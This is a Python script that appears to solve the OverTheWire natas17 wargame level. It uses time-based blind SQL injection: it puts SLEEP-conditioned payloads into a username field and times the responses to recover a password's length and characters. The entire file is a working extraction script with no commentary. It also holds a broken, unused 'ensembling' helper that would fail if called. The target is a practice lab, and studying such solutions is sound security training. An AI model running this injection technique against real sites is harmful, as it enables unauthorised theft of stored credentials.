import requests
import string
import time
from concurrent.futures import ThreadPoolExecutor, as_completed
from collections import Counter

URL = "http://natas17.natas.labs.overthewire.org"
AUTH = ("natas17", "<password>")
CHARACTERS = string.ascii_lowercase + string.ascii_uppercase + string.digits

SLEEP_SECONDS = 3
TIMING_MARGIN = 0.1
SLEEP_THRESHOLD = SLEEP_SECONDS - TIMING_MARGIN

def is_slow(condition):
    start = time.perf_counter()
    requests.post(url=URL, auth=AUTH, data={"username": f'natas18" AND IF({condition}, SLEEP({SLEEP_SECONDS}), 0) #'})
    return (time.perf_counter() - start) > SLEEP_THRESHOLD

def oracle(condition, confirmations=2):
    return all(is_slow(condition) for _ in range(confirmations))

def find_length_of_password():
    lo, hi = 1, 128
    while lo < hi:
        mid = (lo + hi) // 2
        if oracle(f"LENGTH(password) > {mid}"):
            lo = mid + 1
        else:
            hi = mid
        print(f"Guessing password length: {lo} to {hi}\033[K", end="\r", flush=True)
    print(f"Password length: {lo}\033[K", flush=True)
    return lo
PASSWORD_LENGTH = find_length_of_password()

slots = ["."] * PASSWORD_LENGTH

def render():
    print("".join(slots) + "\033[K", end="\r", flush=True)

def find_char_at_index(index):
    for c in CHARACTERS:  
        if oracle(f'BINARY SUBSTRING(password, {index}, 1) = "{c}"'):
            return index, c
    return index, "?"

def brute_force():
    with ThreadPoolExecutor(max_workers=4) as exc:
        futures = {exc.submit(find_char_at_index, i): i for i in range(1, PASSWORD_LENGTH + 1)}
        render()
        for future in as_completed(futures):
            index, char = future.result()
            slots[index - 1] = char
            render()
    print()

def ensembling():
    runs = [brute_force() for _ in range(5)]
    return "".join(
        Counter(chars).most_common(1)[0][0]
        for chars in zip(*runs)
    )

brute_force()

